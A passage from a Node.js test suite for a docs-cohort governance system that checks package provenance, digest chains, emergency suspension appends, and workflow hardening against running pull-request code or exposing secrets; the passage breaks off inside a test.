import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { readFile, writeFile } from "node:fs/promises";
import { join } from "node:path";
import test from "node:test";

import YAML from "yaml";

import {
  assertDocsCohortAppendOnly,
  canonicalDocsManagedAssetDigests,
  cohortEventDigest,
  cohortRecordDigest,
  collectRepositoryInventoryPages,
  DOCS_COHORT_V2_DEPENDENCY_EDGES,
  DOCS_COHORT_V2_PACKAGES,
  DOCS_COHORT_V3_CURRENT_RUNTIME,
  docsRuntimeClosureAuthority,
  docsRuntimeClosureEvidence,
  docsRuntimeClosureProjection,
  docsRuntimeClosureV2Evidence,
  QUALIFIED_DOCS_PROFILE_PATH,
  QUALIFIED_DOCS_SKILL_PATH,
  observeStableRepositoryInventory,
  qualifiedCohortProjection,
  recommendedDocsCohort,
  validateDocsGovernanceReferences,
  validateDocsConsumerLock,
  validateDocsProtocolExceptions,
  validateDocsQualifiedCohorts,
} from "./docs-cohort-policy.mjs";
import { loadJson, validateDocsProtocolPolicy } from "./governance-policy.mjs";
import {
  defaultIsDefaultBranchAncestor,
  renderCallerWorkflowTemplate,
  resolvePublishedRuntimeClosure,
  verifyChangedDocsCohortEvidence,
  verifyDocsAdmissionEvidence,
  verifyDocsCohortEvidence,
  verifyInstalledPackageSignatures,
  verifyPackage,
} from "./verify-docs-cohort-evidence.mjs";
import { verifyPortableArtifact, PORTABLE_PRODUCER_ACTION } from "./docs-portable-consumer.ts";
import {
  validateCohortLifecycleChangedFiles,
  validateEmergencyCohortAppend,
} from "./check-cohort-emergency-append.mjs";
import { resolveForkParents } from "./observe-org-repository-inventory.mjs";

const registrySchema = await loadJson("governance/docs-qualified-cohorts.schema.json");
const authoritativeRegistry = await loadJson("governance/docs-qualified-cohorts.json");
const emptyRegistry = { ...structuredClone(authoritativeRegistry), cohorts: [], events: [] };
const exceptionsSchema = await loadJson("governance/docs-protocol-exceptions.schema.json");
const exceptions = await loadJson("governance/docs-protocol-exceptions.json");
// Synthetic active authority keeps expiry/reference tests independent of the
// current fleet's legitimately empty active-exception set.
const activeException = () => ({
  id: "platform-private-required-checks-github-free",
  repository_id: 1319378484,
  owner: "synthetic-test-owner",
  reason: "Synthetic fixture for active exception validation, not live authority.",
  scope: "required_docs_check",
  authority_source: "governance/code-security-defaults.json",
  authority_exception_id: "platform-private-required-checks-github-free",
  tracking_reference: "governance/docs-protocol-policy-v2.json",
  status: "active",
  last_reviewed_at: "2026-08-16",
  review_after: "2026-09-16",
  expires_at: "2026-11-16",
  review_triggers: ["repository_visibility_changed"],
});
const docsPolicy = await loadJson("governance/docs-protocol-policy-v2.json");
const securityPolicy = await loadJson("governance/code-security-defaults.json");
const appendOnlyWorkflow = await readFile(".github/workflows/docs-cohort-append-only.yml", "utf8");
const admissionWorkflow = await readFile(".github/workflows/docs-admission-evidence.yml", "utf8");
const authorityEvolutionWorkflow = await readFile(
  ".github/workflows/docs-authority-evolution.yml",
  "utf8",
);
const ciWorkflow = await readFile(".github/workflows/ci.yml", "utf8");
const qualifiedWorkflowSource = await readFile(".github/workflows/docs-protocol-check.yml");
const cohortEvidenceVerifierSource = await readFile(
  "scripts/verify-docs-cohort-evidence.mjs",
  "utf8",
);
const producerCallerFixture = await readFile("scripts/fixtures/producer-docs-protocol.yml");
const INTEGRITY = `sha512-${"A".repeat(86)}==`;
const ASSET_CONTENTS = {
  "skills/docs/SKILL.md": "trusted skill\n",
  "assets/docs-protocol.yml":
    "uses: {{REUSABLE_WORKFLOW_REPOSITORY}}/{{REUSABLE_WORKFLOW_PATH}}@{{REUSABLE_WORKFLOW_REVISION}}\n",
  "assets/catalog.json": "{}\n",
  "assets/transition-catalog.json":
    '{"currentSourceExecutors":[],"directTargetBundles":[],"schemaVersion":1}\n',
};
const assetDigest = (path) =>
  `sha256:${createHash("sha256").update(ASSET_CONTENTS[path]).digest("hex")}`;
const renderedCallerDigest = () =>
  `sha256:${createHash("sha256")
    .update(
      "uses: agent-teams-ai/.github/.github/workflows/docs-protocol-check.yml@" +
        "2".repeat(40) +
        "\n",
    )
    .digest("hex")}`;

function policyWithoutLiveCohortBindings() {
  const policy = structuredClone(docsPolicy);
  for (const repository of policy.repositories) {
    delete repository.desired_cohort_generation;
    delete repository.observed_cohort_generation;
    delete repository.exact_cohort_v2_packages;
    delete repository.v3_qualification_coordinates;
    if (
      ["bootstrap_pending", "rollout_pending", "bound"].includes(repository.cohort_binding_status)
    ) {
      repository.repository_lifecycle = "archived";
    }
  }
  const consumer = policy.repositories.find(
    ({ repository }) => repository === "agent-teams-ai/agent-runtime",
  );
  Object.assign(consumer, {
    repository_lifecycle: "active",
    admission_status: "admitted",
    exact_package_version: "0.1.0-rc.1",
    exact_foundation_version: "0.16.1",
    cohort_binding_status: "legacy_pre_cohort",
    desired_cohort_id: null,
    observed_cohort_id: null,
    observed_cohort_record_digest: null,
    observed_cohort_event_digest: null,
    reusable_workflow_revision: "a".repeat(40),
    required_check_context: null,
    observed_default_branch_evidence: null,
    qualification: {
      status: "qualified",
      observed_revision: "b".repeat(40),
      evidence_paths: [
        "package.json",
        consumer.profile_path,
        consumer.caller_workflow_path,
        consumer.qualification_evidence_path,
      ],
    },
  });
  return policy;
}

function runtimeLock() {
  const foundation = "@agent-teams/engineering-foundation@0.18.0-rc.0";
  const docs = "@agent-teams/docs-protocol@0.2.0-rc.0";
  return {
    lockfileVersion: "9.0",
    importers: {
      ".": {
        devDependencies: {
          "@agent-teams/engineering-foundation": {
            specifier: "0.18.0-rc.0",
            version: "0.18.0-rc.0",
          },
          "@agent-teams/docs-protocol": { specifier: "0.2.0-rc.0", version: "0.2.0-rc.0" },
        },
      },
    },
    packages: {
      [foundation]: { resolution: { integrity: INTEGRITY } },
      [docs]: { resolution: { integrity: INTEGRITY } },
    },
    snapshots: {
      [foundation]: {},
      [docs]: { dependencies: { "@agent-teams/engineering-foundation": "0.18.0-rc.0" } },
    },
  };
}

function runtimeClosure() {
  return docsRuntimeClosureAuthority(runtimeLock(), [
    { name: "@agent-teams/engineering-foundation", version: "0.18.0-rc.0", integrity: INTEGRITY },
    { name: "@agent-teams/docs-protocol", version: "0.2.0-rc.0", integrity: INTEGRITY },
  ]);
}

function runtimeClosureEvidence() {
  return docsRuntimeClosureEvidence(runtimeLock(), [
    { name: "@agent-teams/engineering-foundation", version: "0.18.0-rc.0", integrity: INTEGRITY },
    { name: "@agent-teams/docs-protocol", version: "0.2.0-rc.0", integrity: INTEGRITY },
  ]);
}

function cohort() {
  const provenance = (name, version) => ({
    source_repository: "agent-teams-ai/engineering-foundation",
    source_repository_id: 1316243988,
    source_workflow: ".github/workflows/release.yml",
    source_commit: "1".repeat(40),
    workflow_run_id: 123,
    workflow_run_attempt: 1,
    registry_attestation_url: `https://registry.npmjs.org/-/npm/v1/attestations/${name.replace("/", "%2f")}@${version}`,
    workflow_run_url: "https://github.com/agent-teams-ai/engineering-foundation/actions/runs/123",
    signature_verified: true,
  });
  const record = {
    cohort_id: "docs-2026-08-18-rc1",
    channel: "rc",
    packages: [
      {
        name: "@agent-teams/engineering-foundation",
        version: "0.18.0-rc.0",
        integrity: INTEGRITY,
        registry: "https://registry.npmjs.org/",
        published_at: "2026-08-16T00:00:00Z",
        provenance: provenance("@agent-teams/engineering-foundation", "0.18.0-rc.0"),
      },
      {
        name: "@agent-teams/docs-protocol",
        version: "0.2.0-rc.0",
        integrity: INTEGRITY,
        registry: "https://registry.npmjs.org/",
        published_at: "2026-08-16T00:00:00Z",
        provenance: provenance("@agent-teams/docs-protocol", "0.2.0-rc.0"),
      },
    ],
    reusable_workflow: {
      repository: "agent-teams-ai/.github",
      repository_id: 1316243981,
      path: ".github/workflows/docs-protocol-check.yml",
      revision: "2".repeat(40),
      blob_sha: "3".repeat(40),
    },
    schemas: {
      consumer_integration: 1,
      consumer_plan: 1,
      managed_state: 1,
      foundation_plan: 1,
      foundation_journal: 1,
      foundation_receipt: 1,
      foundation_envelope: 5,
      docs_protocol: 1,
    },
    assets: {
      skill: {
        package: "@agent-teams/docs-protocol",
        path: "skills/docs/SKILL.md",
        digest: assetDigest("skills/docs/SKILL.md"),
      },
      caller_workflow: {
        package: "@agent-teams/docs-protocol",
        path: "assets/docs-protocol.yml",
        digest: assetDigest("assets/docs-protocol.yml"),
        rendered_digest: renderedCallerDigest(),
      },
      asset_catalog: {
        package: "@agent-teams/docs-protocol",
        path: "assets/catalog.json",
        digest: assetDigest("assets/catalog.json"),
      },
      transition_catalog: {
        package: "@agent-teams/docs-protocol",
        path: "assets/transition-catalog.json",
        digest: assetDigest("assets/transition-catalog.json"),
      },
    },
    runtime: {
      node: ">=24.18.0 <25",
      pnpm: ">=11.17.0 <12",
      apply_platforms: ["linux", "macos"],
      check_plan_platforms: ["linux", "macos", "windows"],
    },
    runtime_closure: runtimeClosure(),
    eligible_after: "2026-08-18T00:00:00Z",
    upgrade_from: [],
    rollback_to: [],
    canary_repositories: [
      {
        repository_id: 1314129620,
        repository: "agent-teams-ai/agent-runtime",
      },
    ],
    evidence_references: [
      "https://github.com/agent-teams-ai/engineering-foundation/actions/runs/123",
    ],
    record_digest: `sha256:${"0".repeat(64)}`,
  };
  record.record_digest = cohortRecordDigest(record);
  return record;
}

function registry(states = ["PUBLISHED_UNQUALIFIED", "VERIFIED", "COOLDOWN", "QUALIFIED"]) {
  const result = structuredClone(emptyRegistry);
  result.cohorts.push(cohort());
  let previous = null;
  for (const [index, state] of states.entries()) {
    const event = {
      sequence: index + 1,
      cohort_id: result.cohorts[0].cohort_id,
      state,
      effective_at: [
        "2026-08-16T00:00:00Z",
        "2026-08-16T01:00:00Z",
        "2026-08-16T02:00:00Z",
        "2026-08-18T00:00:00Z",
        "2026-08-18T01:00:00Z",
        "2026-08-18T02:00:00Z",
      ][index],
      support_until: null,
      evidence_references: [`governance/evidence/${index + 1}.json`],
      canary_evidence: [],
      previous_event_digest: previous,
      event_digest: `sha256:${"0".repeat(64)}`,
    };
    if (state === "CANARY") {
      const qualified = result.events.find(({ state: priorState }) => priorState === "QUALIFIED");
      event.canary_evidence = [
        {
          repository_id: 1314129620,
          repository: "agent-teams-ai/agent-runtime",
          merge_revision: "7".repeat(40),
          observed_cohort_id: result.cohorts[0].cohort_id,
          observed_record_digest: result.cohorts[0].record_digest,
          observed_event_digest: qualified.event_digest,
          required_context: "docs-protocol / docs-protocol-check",
          integration_id: 15368,
          conclusion: "success",
          check_run_id: 456,
          check_run_url: "https://github.com/agent-teams-ai/agent-runtime/actions/runs/123/job/456",
          workflow_run_id: 123,
          workflow_id: 789,
          caller_workflow_path: ".github/workflows/docs-protocol.yml",
          caller_workflow_digest: result.cohorts[0].assets.caller_workflow.rendered_digest,
        },
      ];
    }
    event.event_digest = cohortEventDigest(event);
    previous = event.event_digest;
    result.events.push(event);
  }
  return result;
}

function reconciledRegistry() {
  const result = registry();
  for (const entry of result.cohorts[0].packages) {
    entry.provenance.reconciliation = {
      workflow_run_attempt: 2,
      release_job_id: 777,
    };
  }
  result.cohorts[0].record_digest = cohortRecordDigest(result.cohorts[0]);
  return result;
}

function registryWithFixForwardSuccessor() {
  const result = registry();
  const prior = result.cohorts[0];
  const successor = structuredClone(prior);
  Object.assign(successor, {
    cohort_id: "docs-2026-08-19-stable1",
    channel: "stable",
    eligible_after: "2026-08-18T01:00:00Z",
    upgrade_from: [prior.cohort_id],
    rollback_to: [],
  });
  successor.record_digest = cohortRecordDigest(successor);
  result.cohorts.push(successor);
  const event = {
    sequence: result.events.length + 1,
    cohort_id: successor.cohort_id,
    state: "PUBLISHED_UNQUALIFIED",
    effective_at: "2026-08-16T00:00:00Z",
    support_until: null,
    evidence_references: ["governance/evidence/stable1-publication.json"],
    canary_evidence: [],
    previous_event_digest: result.events.at(-1).event_digest,
    event_digest: `sha256:${"0".repeat(64)}`,
  };
  event.event_digest = cohortEventDigest(event);
  result.events.push(event);
  return result;
}

function authoritativeRegistryThrough(cohortId, state) {
  const cohortIndex = authoritativeRegistry.cohorts.findIndex(
    ({ cohort_id: candidateId }) => candidateId === cohortId,
  );
  const eventIndex = authoritativeRegistry.events.findIndex(
    ({ cohort_id: candidateId, state: candidateState }) =>
      candidateId === cohortId && candidateState === state,
  );
  assert.ok(cohortIndex >= 0, `Missing authoritative Cohort fixture ${cohortId}`);
  assert.ok(eventIndex >= 0, `Missing authoritative ${state} event for ${cohortId}`);
  const result = structuredClone(authoritativeRegistry);
  result.cohorts = result.cohorts.slice(0, cohortIndex + 1);
  result.events = result.events.slice(0, eventIndex + 1);
  return result;
}

function publishedReader(record, transitionBytes, extraFiles = {}) {
  const files = {
    ...ASSET_CONTENTS,
    "assets/transition-catalog.json": transitionBytes,
    ...extraFiles,
  };
  return async (_entry, paths) =>
    new Map(
      paths.map((path) => {
        const value =
          path === "package.json"
            ? JSON.stringify({
                dependencies: { "@agent-teams/engineering-foundation": record.packages[0].version },
              })
            : files[path];
        assert.notEqual(value, undefined, `Missing published fixture ${path}`);
        return [path, Buffer.isBuffer(value) ? value : Buffer.from(value)];
      }),
    );
}

function defaultBranchEvidence(repository, revision) {
  return {
    default_branch: "main",
    revision,
    required_context: "docs-protocol / docs-protocol-check",
    integration_id: 15368,
    conclusion: "success",
    check_run_id: 456,
    check_run_url: `https://github.com/${repository}/actions/runs/123/job/456`,
    workflow_run_id: 123,
    workflow_id: 789,
    caller_workflow_path: ".github/workflows/docs-protocol.yml",
    caller_workflow_digest: renderedCallerDigest(),
    observed_at: "2026-08-19T04:00:00Z",
  };
}

test("accepts the empty bootstrap registry and one complete qualification chain", () => {
  assert.doesNotThrow(() =>
    validateDocsQualifiedCohorts(structuredClone(authoritativeRegistry), registrySchema),
  );
  assert.doesNotThrow(() =>
    validateDocsQualifiedCohorts(structuredClone(emptyRegistry), registrySchema),
  );
  assert.doesNotThrow(() =>
    validateDocsQualifiedCohorts(registry(), registrySchema, { asOf: "2026-08-18T00:00:00Z" }),
  );
});

test("keeps append-only enforcement trusted and bootstrap-aware", () => {
  assert.match(appendOnlyWorkflow, /pull_request_target:/u);
  assert.match(appendOnlyWorkflow, /edited/u);
  assert.match(appendOnlyWorkflow, /contents: read/u);
  assert.match(appendOnlyWorkflow, /pull-requests: read/u);
  assert.match(appendOnlyWorkflow, /actions\/github-script@[0-9a-f]{40}/u);
  assert.match(appendOnlyWorkflow, /load\(pull\.base\.sha, true\)/u);
  assert.match(appendOnlyWorkflow, /load\(pull\.head\.sha\)/u);
  assert.match(appendOnlyWorkflow, /ref: \$\{\{ github\.event\.pull_request\.base\.sha \}\}/u);
  assert.match(appendOnlyWorkflow, /DOCS_COHORT_BASE_PATH/u);
  assert.match(appendOnlyWorkflow, /verify-docs-cohort-evidence\.mjs/u);
  assert.match(
    appendOnlyWorkflow,
    /Verify live evidence[\s\S]*DOCS_COHORT_EVIDENCE_REF: \$\{\{ github\.event\.pull_request\.head\.sha \}\}/u,
  );
  assert.match(
    appendOnlyWorkflow,
    /GH_TOKEN: \$\{\{ secrets\.DOCS_GOVERNANCE_READ_TOKEN \|\| github\.token \}\}/u,
  );
  assert.match(appendOnlyWorkflow, /--changed-from/u);
  assert.match(appendOnlyWorkflow, /writeFile\(headPath, head/u);
  assert.match(appendOnlyWorkflow, /actions: read/u);
  assert.match(appendOnlyWorkflow, /checks: read/u);
  assert.match(appendOnlyWorkflow, /PR base is stale/u);
  assert.match(appendOnlyWorkflow, /previous_filename/u);
  assert.match(appendOnlyWorkflow, /pull\.base\.ref !== controller\.data\.default_branch/u);
  assert.match(appendOnlyWorkflow, /changedFileCap = 3000/u);
  assert.match(appendOnlyWorkflow, /changed\.length !== pull\.changed_files/u);
  assert.match(appendOnlyWorkflow, /github\.paginate/u);
  assert.match(appendOnlyWorkflow, /core\.setOutput\("mode", "noop"\)/u);
  assert.match(appendOnlyWorkflow, /outputs\.mode != 'noop'/u);
  assert.match(appendOnlyWorkflow, /allowedEvidence/u);
  assert.match(appendOnlyWorkflow, /file\.status !== "added"/u);
  assert.match(appendOnlyWorkflow, /outputs\.mode == 'emergency'/u);
  assert.match(appendOnlyWorkflow, /check-cohort-emergency-append\.mjs/u);
  assert.match(
    appendOnlyWorkflow,
    /outputs\.mode == 'full'[\s\S]*DOCS_COHORT_PNPM_CURRENT_BIN[\s\S]*install/u,
  );
  assert.doesNotMatch(appendOnlyWorkflow, /pull_request\.head\.repo/u);
  assert.match(
    appendOnlyWorkflow,
    /"\$DOCS_COHORT_PNPM_CURRENT_BIN" install --frozen-lockfile --ignore-scripts\s+--ignore-pnpmfile/u,
  );
  assert.doesNotMatch(
    appendOnlyWorkflow,
    /"\$DOCS_COHORT_PNPM_CURRENT_BIN" install[\s\S]{0,160}--ignore-workspace/u,
  );
  assert.match(
    appendOnlyWorkflow,
    /version: 11\.18\.0[\s\S]*dest: \$\{\{ runner\.temp \}\}\/docs-cohort-pnpm-v1/u,
  );
  assert.match(
    appendOnlyWorkflow,
    /version: 11\.20\.0[\s\S]*dest: \$\{\{ runner\.temp \}\}\/docs-cohort-pnpm-v2/u,
  );
  assert.match(
    appendOnlyWorkflow,
    /DOCS_COHORT_PNPM_V1_BIN: \$\{\{ steps\.pnpm-v1\.outputs\.bin_dest \}\}\/pnpm/u,
  );
  assert.match(
    appendOnlyWorkflow,
    /DOCS_COHORT_PNPM_V2_BIN: \$\{\{ steps\.pnpm-v2\.outputs\.bin_dest \}\}\/pnpm/u,
  );
  assert.match(
    appendOnlyWorkflow,
    /test "\$\(cd "\$probe_root" && "\$DOCS_COHORT_PNPM_V1_BIN" --version\)" = "11\.18\.0"/u,
  );
  assert.match(
    appendOnlyWorkflow,
    /test "\$\(cd "\$probe_root" && "\$DOCS_COHORT_PNPM_V2_BIN" --version\)" = "11\.20\.0"/u,
  );
  assert.match(
    appendOnlyWorkflow,
    /version: 11\.28\.10[\s\S]*dest: \$\{\{ runner\.temp \}\}\/docs-cohort-pnpm-current/u,
  );
  assert.match(
    appendOnlyWorkflow,
    /test "\$\(cd "\$probe_root" && "\$DOCS_COHORT_PNPM_CURRENT_BIN" --version\)" = "11\.28\.10"/u,
  );
  assert.match(
    appendOnlyWorkflow,
    /DOCS_COHORT_PNPM_CURRENT_BIN: \$\{\{ steps\.pnpm-current\.outputs\.bin_dest \}\}\/pnpm/u,
  );
  assert.match(appendOnlyWorkflow, /mktemp -d "\$RUNNER_TEMP\/docs-cohort-pnpm-probe\.XXXXXX"/u);
  assert.match(
    appendOnlyWorkflow,
    /manage-package-manager-versions=false.*"\$probe_root\/\.npmrc"/u,
  );
  assert.match(appendOnlyWorkflow, /test ! -e "\$probe_root\/package\.json"/u);
  const pnpmCurrentSetup = appendOnlyWorkflow.indexOf("- id: pnpm-current");
  const pnpmV1Setup = appendOnlyWorkflow.indexOf("- id: pnpm-v1");
  const setupNode = appendOnlyWorkflow.indexOf("uses: actions/setup-node@");
  const pnpmV2Setup = appendOnlyWorkflow.indexOf("- id: pnpm-v2");
  const verifyPnpm = appendOnlyWorkflow.indexOf("Verify trusted package-manager binaries");
  const baseInstall = appendOnlyWorkflow.indexOf("Install trusted base dependencies");
  assert.ok(
    pnpmV1Setup >= 0 &&
      pnpmCurrentSetup >= 0 &&
      pnpmCurrentSetup < setupNode &&
      setupNode < pnpmV1Setup &&
      pnpmV1Setup < pnpmV2Setup &&
      pnpmV2Setup < baseInstall,
    "setup-node cache resolution uses patched pnpm before historical resolver installation",
  );
  const pnpmV1SetupStep = appendOnlyWorkflow.slice(pnpmV1Setup, pnpmV2Setup);
  const pnpmV2SetupStep = appendOnlyWorkflow.slice(pnpmV2Setup, verifyPnpm);
  assert.match(
    pnpmV1SetupStep,
    /package_json_file: governance\/docs-qualified-cohorts\.schema\.json/u,
    "historical v1 setup must not read the current root packageManager authority",
  );
  assert.match(
    pnpmV2SetupStep,
    /package_json_file: governance\/docs-qualified-cohorts\.schema\.json/u,
    "v2 setup must not read the conflicting v1 root packageManager authority",
  );
  assert.doesNotMatch(appendOnlyWorkflow, /\brun:\s+pnpm\b/u);
  const emergencyStart = appendOnlyWorkflow.indexOf(
    "Validate negative emergency append without network dependencies",
  );
  const liveEvidenceStart = appendOnlyWorkflow.indexOf(
    "Verify live evidence for every appended Cohort record or event",
  );
  assert.ok(emergencyStart >= 0 && emergencyStart < liveEvidenceStart);
  const emergencyStep = appendOnlyWorkflow.slice(emergencyStart, liveEvidenceStart);
  const liveEvidenceStep = appendOnlyWorkflow.slice(liveEvidenceStart);
  assert.doesNotMatch(emergencyStep, /DOCS_COHORT_PNPM_V[12]_BIN/u);
  assert.match(
    liveEvidenceStep,
    /DOCS_COHORT_PNPM_V1_BIN: \$\{\{ steps\.pnpm-v1\.outputs\.bin_dest \}\}\/pnpm/u,
  );
  assert.match(
    liveEvidenceStep,
    /DOCS_COHORT_PNPM_V2_BIN: \$\{\{ steps\.pnpm-v2\.outputs\.bin_dest \}\}\/pnpm/u,
  );
});

test("stages authority evolution without executing pull-request code", () => {
  assert.match(authorityEvolutionWorkflow, /pull_request_target:/u);
  assert.match(authorityEvolutionWorkflow, /actions\/github-script@[0-9a-f]{40}/u);
  assert.match(authorityEvolutionWorkflow, /contents: read/u);
  assert.match(authorityEvolutionWorkflow, /pull-requests: read/u);
  assert.match(authorityEvolutionWorkflow, /github\.paginate/u);
  assert.match(authorityEvolutionWorkflow, /changed\.length !== pull\.changed_files/u);
  assert.match(authorityEvolutionWorkflow, /pull\.head\.repo\.full_name !==/u);
  assert.match(authorityEvolutionWorkflow, /branch\.data\.commit\.sha !== pull\.base\.sha/u);
  assert.match(authorityEvolutionWorkflow, /scripts\/verify-docs-consumer-gate\.mjs/u);
  assert.match(authorityEvolutionWorkflow, /scripts\/verify-docs-consumer-gate\.test\.mjs/u);
  assert.match(authorityEvolutionWorkflow, /docs\/decisions\/0001-qualified-docs-cohorts\.md/u);
  assert.match(authorityEvolutionWorkflow, /\.github\/workflows\/docs-authority-evolution\.yml/u);
  assert.doesNotMatch(authorityEvolutionWorkflow, /actions\/checkout|\brun:/u);
  assert.doesNotMatch(authorityEvolutionWorkflow, /secrets\.|pull_request\.head\.sha/u);
});

test("keeps admission credentials out of PR-head execution", () => {
  assert.doesNotMatch(ciWorkflow, /DOCS_GOVERNANCE_READ_TOKEN|secrets\./u);
  assert.match(admissionWorkflow, /pull_request_target:/u);
  assert.match(admissionWorkflow, /ref: \$\{\{ github\.event\.pull_request\.base\.sha \}\}/u);
  assert.match(admissionWorkflow, /pull\.head\.repo\.full_name !==/u);
  assert.match(admissionWorkflow, /Admission changes from forks are not eligible/u);
  assert.match(admissionWorkflow, /tree\(pull\.head\.sha\)/u);
  assert.match(
    admissionWorkflow,
    /async function loadHead\(filePath\)[\s\S]*newTree\.get\(filePath\)/u,
  );
  assert.match(admissionWorkflow, /github\.rest\.git\.getBlob\([\s\S]*file_sha: entry\.sha/u);
  assert.match(admissionWorkflow, /digest !== response\.data\.sha \|\| digest !== entry\.sha/u);
  assert.match(
    admissionWorkflow,
    /GH_TOKEN: \$\{\{ secrets\.DOCS_GOVERNANCE_READ_TOKEN \|\| github\.token \}\}/u,
  );
  assert.match(
    admissionWorkflow,
    /DOCS_GOVERNANCE_READ_TOKEN: \$\{\{ secrets\.DOCS_GOVERNANCE_READ_TOKEN \}\}/u,
  );
  assert.match(admissionWorkflow, /verify-docs-admission-change\.mjs/u);
  assert.match(
    admissionWorkflow,
    /const policyPath = "governance\/docs-protocol-policy-v2\.json"/u,
  );
  assert.match(admissionWorkflow, /"governance\/docs-protocol-policy\.json"/u);
  assert.match(admissionWorkflow, /"governance\/docs-protocol-policy-v2\.schema\.json"/u);
  assert.match(admissionWorkflow, /\.pnpmfile\.cjs/u);
  assert.match(admissionWorkflow, /hardAuthority\.has\(entry\) \|\| isInstallAuthority\(entry\)/u);
  const admissionScope = admissionWorkflow.indexOf("const changesAdmission");
  const unrelatedNoop = admissionWorkflow.indexOf("if (!changesAdmission)");
  const authorityClassifier = admissionWorkflow.indexOf("const authority");
  assert.ok(
    admissionScope >= 0 && admissionScope < unrelatedNoop && unrelatedNoop < authorityClassifier,
    "unrelated Cohort PRs must no-op before admission-only authority classification",
  );
  assert.match(
    admissionWorkflow,
    /pnpm install --frozen-lockfile --ignore-scripts\s+--ignore-pnpmfile/u,
  );
  assert.doesNotMatch(
    admissionWorkflow,
    /pnpm install --frozen-lockfile --ignore-scripts\s+--ignore-pnpmfile --ignore-workspace/u,
  );
  assert.doesNotMatch(admissionWorkflow, /pull_request\.head\.repo[\s\S]*actions\/checkout/u);
});

test("materializes a first PUBLISHED Cohort closure from the exact PR head", () => {
  assert.match(appendOnlyWorkflow, /allowedRuntimeClosure/u);
  assert.match(appendOnlyWorkflow, /headCohorts\.slice\(baseCohorts\.length\)/u);
  assert.match(appendOnlyWorkflow, /requiredNewClosures[\s\S]*addedClosures/u);
  assert.match(appendOnlyWorkflow, /status === "added" && prior === undefined/u);
  assert.match(
    appendOnlyWorkflow,
    /New runtime closure evidence must be create-only and referenced exactly/u,
  );
  assert.match(
    appendOnlyWorkflow,
    /Verify live evidence[\s\S]*DOCS_COHORT_EVIDENCE_REF: \$\{\{ github\.event\.pull_request\.head\.sha \}\}/u,
  );
});

async function materializeCohort(
  files,
  base = registry(["PUBLISHED_UNQUALIFIED"]),
  head = registry(["PUBLISHED_UNQUALIFIED", "VERIFIED"]),
  workflow = appendOnlyWorkflow,
) {
  const source = YAML.parse(workflow).jobs["trusted-validation"].steps[0].with.script;
  const execute = new (Object.getPrototypeOf(async function () {}).constructor)(
    "context",
    "github",
    "core",
    "require",
    "process",
    source,
  );
  const outputs = new Map(),
    writes = new Map(),
    failures = [];
  let reads = 0;
  const pull = {
    number: 1,
    changed_files: files.length,
    base: { ref: "main", sha: "a".repeat(40) },
    head: { sha: "b".repeat(40) },
  };
  const github = {
    paginate: async () => files,
    rest: {
      pulls: { listFiles: () => {} },
      repos: {
        get: async () => ({ data: { default_branch: "main" } }),
        getBranch: async () => ({ data: { commit: { sha: pull.base.sha } } }),
        getContent: async ({ path, ref }) => {
          assert.equal(path, "governance/docs-qualified-cohorts.json");
          reads++;
          assert.ok([pull.base.sha, pull.head.sha].includes(ref));
          return {
            data: {
              type: "file",
              encoding: "base64",
              content: Buffer.from(JSON.stringify(ref === pull.base.sha ? base : head)).toString(
                "base64",
              ),
            },
          };
        },
      },
    },
  };
  await execute(
    { repo: { owner: "agent-teams-ai", repo: ".github" }, payload: { pull_request: pull } },
    github,
    {
      setFailed: (message) => failures.push(message),
      setOutput: (key, value) => outputs.set(key, value),
    },
    (name) =>
      name === "node:path"
        ? { join }
        : {
            writeFile: async (path, bytes, options) => {
              assert.equal(options.flag, "wx");
              writes.set(path, bytes);
            },
          },
    { env: { RUNNER_TEMP: "/TEST-runner" } },
  );
  return { outputs, writes, failures, reads };
}

test("Cohort workflow no-ops ordinary dependency PRs and rejects mixed dependencies or renamed hooks only in data mode", async () => {
  const registryFile = { filename: "governance/docs-qualified-cohorts.json", status: "modified" };
  for (const file of [
    { filename: "package.json", status: "modified" },
    { filename: "pnpm-lock.yaml", status: "modified" },
    { filename: "scripts/ordinary-TEST.mjs", status: "added" },
    {
      filename: "governance/evidence/docs-cohorts/TEST.md",
      previous_filename: "scripts/.pnpmfile.cjs",
      status: "renamed",
    },
  ]) {
    const ordinary = await materializeCohort([file]);
    assert.deepEqual(ordinary.failures, []);
    assert.equal(ordinary.outputs.get("mode"), "noop");
    assert.equal(ordinary.reads, 0);
    assert.equal(ordinary.writes.size, 0);
    const mixed = await materializeCohort([registryFile, file]);
    assert.equal(mixed.failures.length, 1);
    assert.equal(mixed.writes.size, 0);
    assert.equal(mixed.reads, 0);
  }
});

test("Cohort data mode retains full validation and the dependency-free negative emergency route", async () => {
  const files = [{ filename: "governance/docs-qualified-cohorts.json", status: "modified" }];
  const full = await materializeCohort(files);
  assert.deepEqual(full.failures, []);
  assert.equal(full.outputs.get("mode"), "full");
  const base = registry([
    "PUBLISHED_UNQUALIFIED",
    "VERIFIED",
    "COOLDOWN",
    "QUALIFIED",
    "CANARY",
    "RECOMMENDED",
  ]);
  const head = structuredClone(base);
  head.events.push({ ...head.events.at(-1), state: "SUSPENDED" });
  const emergency = await materializeCohort(files, base, head);
  assert.deepEqual(emergency.failures, []);
  assert.equal(emergency.outputs.get("mode"), "emergency");
  for (const result of [full, emergency]) {
    assert.equal(result.reads, 2);
    assert.equal(result.writes.size, 3);
  }
});

if (process.env.S4_OLD_COHORT) {
  test("accepted dependency-only no-op fails against historical trusted-validation", async () => {
    const old = await readFile(process.env.S4_OLD_COHORT, "utf8");
    const result = await materializeCohort(
      [{ filename: "package.json", status: "modified" }],
      undefined,
      undefined,
      old,
    );
    assert.ok(result.failures.some((message) => message.includes("Authority files require")));
  });
}

test("validates a negative emergency append without npm or third-party modules", () => {
  const previous = registry([
    "PUBLISHED_UNQUALIFIED",
    "VERIFIED",
    "COOLDOWN",
    "QUALIFIED",
    "CANARY",
    "RECOMMENDED",
  ]);
  const current = structuredClone(previous);
  const event = {
    sequence: current.events.length + 1,
    cohort_id: current.cohorts[0].cohort_id,
    state: "SUSPENDED",
    effective_at: "2026-08-18T03:00:00Z",
    support_until: null,
    evidence_references: ["governance/evidence/docs-cohorts/emergency.json"],
    canary_evidence: [],
    previous_event_digest: current.events.at(-1).event_digest,
    event_digest: `sha256:${"0".repeat(64)}`,
  };
  event.event_digest = cohortEventDigest(event);
  current.events.push(event);
  assert.equal(
    validateEmergencyCohortAppend(previous, current, Date.parse("2026-08-18T03:00:00Z")),
    1,
  );
  current.policy.authority = "forged";
  assert.throws(
    () => validateEmergencyCohortAppend(previous, current, Date.parse("2026-08-18T03:00:00Z")),
    /cannot change Cohort policy/u,
  );

